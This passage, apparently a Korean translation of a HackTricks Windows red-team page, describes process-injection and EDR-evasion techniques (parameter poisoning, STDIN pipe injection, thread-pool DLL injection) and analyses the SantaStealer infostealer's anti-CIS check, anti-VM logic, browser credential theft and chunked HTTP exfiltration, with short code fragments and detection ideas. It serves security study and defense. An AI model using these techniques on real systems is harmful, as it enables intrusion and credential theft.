3. 이미 반환된 `PROCESS_INFORMATION`의 주 스레드 핸들을 재사용합니다.
4. `NtSetContextThread`로 실행 흐름을 리디렉션합니다(`CONTEXT_CONTROL`, `RIP` 덮어쓰기).

일반적인 스레드 하이재킹 작업 흐름과 달리, 이 방법은 `SuspendThread` / `ResumeThread`가 **필요하지 않습니다** . 반환된 주 스레드 핸들에서 직접 컨텍스트를 변경할 수 있습니다.

이 방법은 삽입을 감시할 때 흔히 모니터링되는 여러 API를 피합니다:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- 대개 `SuspendThread` / `ResumeThread`도 사용합니다.

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>널 바이트 제한과 단계별 셸코드

세 가지 전달 수단은 모두 **문자열 또는 문자열과 유사한 데이터**이므로, `0x00`이 포함된 원시 페이로드는 전송 중 잘립니다. 실용적인 우회 방법은 런타임에 상수를 재구성한 뒤 임의의 두 번째 단계를 로드하는 **널 바이트 없는 첫 단계**를 사용하는 것입니다.

간단한 패턴은 XOR 기반 상수 합성입니다:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

이 방법을 사용하면 전송되는 매개변수에 널 바이트를 포함하지 않고도 첫 단계에서 스택 문자열, API 인수, DLL 경로 또는 두 번째 단계 셸코드 로더를 구성할 수 있습니다.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>첫 단계에서 스택 기반 API 호출

첫 번째 단계에서 `LoadLibraryA`와 같은 API를 호출해야 하는 경우 다음을 수행할 수 있습니다.

- 대상 스택에 문자열/버퍼를 푸시합니다.
- **32바이트 x64 섀도 공간**을 예약합니다.
- `RCX`, `RDX`, `R8`, `R9`을 상수 또는 `RSP` 상대 포인터로 설정합니다.
- 호출 전에 `RSP`를 **16바이트 정렬** 상태로 유지합니다.

그런 다음 두 번째 단계를 스택에서 `PAGE_READWRITE` 할당 영역으로 복사하고, `VirtualProtect`로 `PAGE_EXECUTE_READ`로 변경한 뒤 해당 영역으로 점프하면 직접적인 RWX 할당을 피할 수 있습니다.

### <span class="translation-source-anchor" id="detection-ideas"></span>탐지 아이디어

작성자들이 언급한 유용한 탐지 지점:

- `VirtualProtectEx` / `NtProtectVirtualMemory`를 사용해 **프로세스 매개변수 페이지를 실행 가능 상태로 변경**
- 이 보호 속성 변경 뒤에 `SetThreadContext` / `NtSetContextThread` 호출
- `PEB`를 원격으로 읽은 뒤 `RTL_USER_PROCESS_PARAMETERS` 읽기
- 프로세스 생성 중 비정상적으로 길거나 엔트로피가 높은 `lpCommandLine`, `lpEnvironment` 또는 `STARTUPINFO.lpReserved` 값

### <span class="translation-source-anchor" id="notes"></span>참고

- P3는 **프로세스 간 전송 기법**이지 그 자체로 완전한 실행 기법은 아닙니다. 복사된 매개변수에는 여전히 실행 권한을 부여하고 실행 흐름을 리디렉션하는 방법이 필요합니다.
- 작성자들은 `RtlCreateProcessReflection` / Dirty Vanity를 검토했지만, 내부적으로 `NtWriteVirtualMemory` 및 `NtCreateThreadEx` 같은 의심스러운 원시 기능을 호출하기 때문에 제외했습니다.

스레드 설명을 통해 **기존** Windows 프로세스에 페이로드를 전달한 뒤 대기 중인 스레드의 반환 주소를 하이재킹하는 방법은 [스레드 이름 호출 및 대기 스레드 하이재킹](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md)을 참조하세요.

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>콘솔 STDIN 파이프 인젝션

대화형 콘솔 자식 프로세스도 **페이로드 전송 원시 기능**으로 사용할 수 있습니다. 인젝터는 자식 프로세스의 표준 입력을 파이프로 리디렉션하고, 마커 뒤에 셸코드를 전송합니다. 콘솔 프로그램이 데이터를 자체 전용 메모리에 읽어 들이면, 인젝터는 해당 버퍼를 찾아 실행 가능하게 만든 다음 자식 스레드의 실행 흐름을 그쪽으로 리디렉션합니다. 이 방법은 `VirtualAllocEx` 및 `WriteProcessMemory`를 사용하지 않지만, 일반적인 EDR 우회가 아니라 여전히 프로세스 인젝션입니다.<sup>[[41]](#references)</sup>

"명명된 파이프"라고 설명되어 있지만, 참조 구현은 `CreatePipe`를 호출해 **익명 파이프**를 생성합니다. Windows는 내부적으로 익명 파이프를 고유한 이름의 파이프 객체로 구현하지만, PoC는 `\\.\pipe\<name>` 경로를 지정하지도 않고 `CreateNamedPipe`를 호출하지도 않습니다. 기본 보안 설명자를 사용해 상속 가능한 핸들을 생성하고, 읽기 핸들을 `STARTUPINFO.hStdInput`에 설정하고, `STARTF_USESTDHANDLES`를 지정한 뒤 핸들 상속을 활성화해 새 자식 프로세스를 실행합니다. 따라서 이 PoC는 제공된 콘솔 실행 파일을 시작하며, 해당 파이프를 기존 프로세스에 연결하지 않습니다.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>참조 워크플로

구현은 다음 절차를 따릅니다.<sup>[[41]](#references)</sup>

1. 자식 프로세스의 `STDIN` 및 `STDOUT`용 익명 파이프 쌍을 만듭니다. 부모 측 핸들의 상속을 해제하고, 프로세스를 만든 후 부모에서 자식 측 복제 핸들을 닫습니다.
2. `CREATE_NEW_CONSOLE`을 사용해 `netsh.exe` 또는 `nslookup.exe` 같은 대화형 실행 파일을 시작합니다. 자식 프로세스는 리디렉션된 표준 핸들을 상속합니다.
3. 부모 측 `STDIN` 핸들을 통해 `WriteFile`로 완전한 바이너리 `rawData` 배열을 보냅니다. 콘솔 프로그램은 바이트를 읽어 들이고, 그 사본을 자체 커밋된 메모리 영역 중 하나에 남깁니다.
4. `VirtualQueryEx`로 자식 프로세스의 주소 공간을 순회하고, `ReadProcessMemory`로 후보 `MEM_PRIVATE` 영역을 읽은 다음, `rawData`의 시작 부분에 있는 마커를 검색합니다.
5. `VirtualProtectEx`로 발견한 버퍼를 `PAGE_EXECUTE_READWRITE`로 변경합니다.
6. 주 스레드를 찾아 일시 중지하고, `NtSetContextThread`로 `RIP`를 `found_address + 0x19`로 설정한 다음 스레드를 다시 시작합니다.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

제공된 구현은 x64 전용입니다. `CONTEXT.Rip`를 수정하며, 내장된 페이로드도 x64 셸코드입니다. `rawData`는 25바이트 마커로 시작하므로 실행 가능한 바이트는 16진수 오프셋 `0x19`에서 시작합니다. 페이로드를 바꿀 때는 이 레이아웃을 유지하거나 마커, 검색 벡터, 배열 크기, 실행 오프셋을 함께 업데이트하세요. 소스 주석에는 `0x0A`, `0x0D`, `0x1A`도 사용할 수 없는 문자로 나열되어 있습니다. 이 워크플로는 자식 프로세스의 토큰이나 권한을 변경하지 않습니다.<sup>[[41]](#references)</sup>

소규모 네이티브 헬퍼와 페이로드 컴파일 패턴은 [Windows C 페이로드](windows-local-privilege-escalation/windows-c-payloads.md)를 참조하세요.

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>셸코드 없는 스레드 풀 콜백 DLL 인젝션(DLLParty)

DLLParty는 PoolParty 방식의 스레드 풀 인젝션을 변형해, 주입된 콜백 스텁을 실행하는 대신 기존 대상 작업자 스레드가 `LoadLibraryA`를 호출하도록 합니다. 디스패치 기본 요소는 대상 풀의 I/O 완료 포트에 큐에 넣는 `TP_DIRECT` 완료 항목입니다. 이 방식은 프로세스 권한을 우회하지 않습니다. PoC는 `OpenProcess(PROCESS_ALL_ACCESS)`를 호출하며, 대상 메모리를 읽고 쓸 수 있어야 하고 작업자 팩토리 및 완료 포트 핸들을 복제할 수 있어야 합니다.<sup>[[46]](#references)[[47]](#references)</sup>

Windows x64에서 작업자 스레드는 스택에 할당된 `TP_CALLBACK_INSTANCE`의 포인터를 첫 번째 콜백 인자인 `RCX`에 전달합니다. `LoadLibraryA`는 같은 포인터를 `LPCSTR`로 해석합니다. 테스트한 경로에서 `TppWorkerThread`는 `RSP+0x178`에 포인터를 만들고, 이 객체에 대한 첫 번째 일반 쓰기는 `RSP+0x1d0`에서 수행됩니다. 따라서 이 0x58바이트 접두 영역에 들어가는 널 종료 DLL 경로는 디스패치 전에 덮어쓰이지 않고 인스턴스의 시작 부분에 놓일 수 있습니다. 이는 특정 빌드에서 관찰된 동작이며, 문서화된 Windows ABI 보장은 아닙니다.<sup>[[46]](#references)[[47]](#references)</sup>

참조 워크플로는 다음과 같습니다.<sup>[[46]](#references)[[47]](#references)</sup>

1. `NtQuerySystemInformation(SystemHandleInformation)`으로 대상의 핸들을 열거하고 객체 유형을 조회해 `TpWorkerFactory`를 식별합니다. 작업자 팩토리 핸들을 복제하고 `WorkerFactoryBasicInformation`을 조회합니다. `StartParameter`에서 원격 `TP_POOL`을 확인할 수 있습니다. `TotalWorkerCount == 0`인 팩토리는 건너뜁니다.
2. `TP_POOL.CompletionPort`를 읽고 풀의 비공개 작업자 목록을 순회합니다. 테스트한 Windows 10 19045 x64 빌드(`ntdll.dll 10.0.19041.4842`)에서는 헤드가 `pool+0x60`에 있고, 각 링크는 `worker+0x10`에 있으므로 콜백 인스턴스 슬롯인 `worker+0x38`은 `link+0x28`과 같습니다. PoC는 포인터 정렬, 링크의 상호 참조, 풀 소속 여부, 0이 아닌 스레드 ID, 중복 노드, 안정적인 목록 헤드를 확인합니다.
3. 대기 중인 완료 항목은 어느 작업자든 처리할 수 있으므로 복구한 **모든** 작업자 슬롯에 DLL 경로를 기록합니다. 쓰기 가능한 대상 메모리에 `TP_DIRECT`를 두고 `Callback = LoadLibraryA`로 설정합니다. PoC는 `VirtualAllocEx` 대신 작업자 스택의 `last_slot-0x500`을 사용합니다. 이 오프셋은 실험적으로 정한 값이므로 활성 스택 데이터와 충돌해서는 안 됩니다.
4. 대상 완료 포트 핸들을 복제하고 `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`을 호출합니다. 원격 `TP_DIRECT` 주소가 완료 키입니다. 그러면 기존 작업자가 덮어쓴 콜백 인스턴스 포인터를 사용해 `LoadLibraryA`를 호출하고, 대상에서 이미 접근할 수 있는 DLL을 로드합니다.

PoC는 대상 PID(`DLLParty.exe <target_pid>`)를 입력받으며 `DLLParty.cpp`에 하드코딩된 DLL 경로를 사용합니다. x64 실행 파일을 빌드하기 전에 대상에서 접근할 수 있는 경로를 설정하세요. 또한 자체 프로세스의 `LoadLibraryA` 주소를 원격 콜백으로 사용하므로, 해당 주소가 대상에서도 유효하다고 가정합니다. 이 코드는 경로 길이가 0x58바이트 접두부를 넘는지 확인하지 않으며, 작업자 순회에서 슬롯을 찾았는지 확인하지 않은 채 마지막 요소를 인덱싱합니다. 대상 빌드에서 비공개 오프셋, 스택 레이아웃, 쓰기 가능한 공간을 다시 검증하세요. `CreateRemoteThreadEx`, 셸코드, `VirtualAllocEx`를 사용하지 않더라도 프로세스 간 쓰기나 DLL 로드 텔레메트리가 사라지는 것은 아닙니다.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>파일리스 회피 및 자격 증명 탈취를 위한 SantaStealer의 공격 기법

SantaStealer(BluelineStealer라고도 함)는 최신 정보 탈취 악성코드가 AV 우회, 분석 방해, 자격 증명 접근을 단일 워크플로에 결합하는 방식을 보여 줍니다.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>키보드 레이아웃 확인 및 샌드박스 지연

- 구성 플래그(`anti_cis`)는 `GetKeyboardLayoutList`를 통해 설치된 키보드 레이아웃을 열거합니다. 키릴 문자 레이아웃이 발견되면 샘플은 빈 `CIS` 마커를 남기고 정보 탈취 모듈을 실행하기 전에 종료합니다. 따라서 제외 대상 로캘에서는 절대 실행되지 않으면서도 헌팅에 활용할 흔적을 남깁니다.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>다층적인 `check_antivm` 로직

- 변형 A는 프로세스 목록을 순회하며 사용자 정의 롤링 체크섬으로 각 이름을 해시한 뒤 디버거 및 샌드박스용 내장 차단 목록과 대조합니다. 컴퓨터 이름에도 같은 체크섬을 적용하고 `C:\analysis`와 같은 작업 디렉터리도 확인합니다.
- 변형 B는 시스템 속성(프로세스 수 하한, 최근 가동 시간)을 검사하고, VirtualBox 추가 기능을 탐지하기 위해 `OpenServiceA("VBoxGuest")`를 호출하며, 단일 단계 실행을 감지하기 위해 대기 전후의 시간을 확인합니다. 하나라도 탐지되면 모듈을 실행하기 전에 중단합니다.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>파일리스 헬퍼 및 이중 ChaCha20 리플렉티브 로딩

- 기본 DLL/EXE에는 Chromium 자격 증명 헬퍼가 내장되어 있습니다. 이 헬퍼는 디스크에 드롭되거나 메모리에 수동으로 매핑되며, 파일리스 모드에서는 헬퍼 파일을 남기지 않고 자체적으로 가져오기 항목과 재배치를 처리합니다.
- 이 헬퍼는 ChaCha20으로 두 번 암호화된 2단계 DLL을 저장합니다(32바이트 키 두 개와 12바이트 논스 두 개). 두 번의 복호화가 끝나면 블롭을 리플렉티브 방식으로 로드하고(`LoadLibrary` 사용 안 함), [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)에서 파생된 `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup` 내보내기 함수를 호출합니다.<sup>[[25]](#references)</sup>
- ChromElevator 루틴은 직접 시스템 호출을 사용하는 리플렉티브 프로세스 홀로잉으로 실행 중인 Chromium 브라우저에 주입하고, AppBound Encryption 키를 상속한 뒤, ABE 강화 조치에도 불구하고 SQLite 데이터베이스에서 암호, 쿠키, 신용카드 정보를 직접 복호화합니다.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>모듈식 메모리 내 수집 및 청크 단위 HTTP 유출

- `create_memory_based_log`는 전역 `memory_generators` 함수 포인터 테이블을 순회하며, 활성화된 각 모듈(Telegram, Discord, Steam, 스크린샷, 문서, 브라우저 확장 프로그램 등)마다 스레드 하나를 생성합니다. 각 스레드는 공유 버퍼에 결과를 기록하고 약 45초의 스레드 조인 대기 시간 후 파일 개수를 보고합니다.
- 작업이 끝나면 정적으로 링크된 `miniz` 라이브러리를 사용해 모든 항목을 `%TEMP%\\Log.zip`으로 압축합니다. 그런 다음 `ThreadPayload1`은 15초간 대기한 뒤 HTTP POST를 통해 아카이브를 10MB 청크 단위로 `http://<C2>:6767/upload`에 전송하고, 브라우저의 `multipart/form-data` 경계값(`----WebKitFormBoundary***`)을 위조합니다. 각 청크에는 `User-Agent: upload`, `auth: <build_id>`, 선택 항목인 `w: <campaign_tag>`가 추가되며, 마지막 청크에는 `complete: true`가 추가되어 C2가 재조립이 완료된 것을 알 수 있게 합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [고급 회피 기법: 정밀 모듈 스톰핑](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit – 블로그](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – 콜 스택: 더는 멀웨어에 봐주지 않는다](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – 문서](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – 샘플](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – 샘플](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – 콜 스택 스푸핑 PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – DarkCloud Stealer의 새로운 감염 체인과 ConfuserEx 기반 난독화](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – 제로 트러스트를 믿어도 될까요? Zscaler의 보안 상태 검사 우회](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – ToolShell 이전: Storm-2603의 이전 랜섬웨어 작전 살펴보기](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: 포워딩된 내보내기 항목 악용](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Windows 11 포워딩된 내보내기 항목 목록(apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – 동적 링크 라이브러리 검색 순서](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – 프로세스 보안 및 액세스 권한](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – EKU 참조(MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – 프로세스 모니터](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [CreateProcessAsPPL 실행기](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – 보호된 프로세스 라이트(PPL)의 지원을 받아 EDR에 대응하기](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – 폴더 리디렉션 기법으로 Windows Defender의 보호막 무너뜨리기](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – mklink 명령 참조](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – 순수한 장막 아래: RAT에서 빌더, 코더까지](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer가 찾아온다: 새롭고 야심 찬 정보 탈취 악성코드](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Chrome 앱 바인딩 암호화 복호화](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: API 추적으로 Node.js 악성코드 무력화하기](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [잠자는 숲속의 미녀: Crystal Palace로 Adaptix 재우기](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – 프로세스 매개변수 오염](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [오렌지 사이버디펜스 – p3 로더](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [잠자는 숲속의 미녀 II: CFG, CET, 스택 스푸핑](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Ekko 수면 난독화](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Dotnet ETW 숨기기](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - 레드팀 작전에서 Chrome 원격 데스크톱 악용하기: 실전 가이드](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged: Defender의 복구 드라이버를 커널 작업 프리미티브로 무기화하기](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [덤프-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [MDSec Function Peekaboo 동반 코드](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo: LLVM을 사용해 스스로를 숨기는 함수 만들기](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft 학습 - VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - InjectSetConsole 소스 코드](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - CreatePipe 함수](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - 리디렉션된 입력 및 출력을 사용해 자식 프로세스 만들기](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: WasmForge로 C# 도구 재구성하기](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - C# / .NET 프로젝트 컴파일](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [DLLParty 개념 증명 및 소스 코드](https://github.com/epersic/DLLParty)
- [47] [DLLParty — 셸코드 없는 DLL 주입을 위한 스레드 풀 내부 기능 악용](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [EMBER2024 벤치마크 데이터 세트 및 thrember 도구](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [EMBER2024를 사용한 레드팀 임플란트 평가](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – 머신 러닝 기반 탐지 회피](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – NetamLoader XAML 기반 .NET 로딩 프레임워크](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – AMSI_RESULT 열거형](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – IAntimalware::Scan 메서드](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - 2CLoader 기술 분석](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [tprtdll-Injection 개요 및 내보내기 목록](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [Trusted-twin 자체 주입 PoC](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [Trusted-twin 프로세스 간 주입 PoC](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [스크립트 블록 밀반입 연구 논문](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [BC-SECURITY ScriptBlock 밀수 PowerShell PoC](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [iPurple 스크립트 블록 밀수 분석 글](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
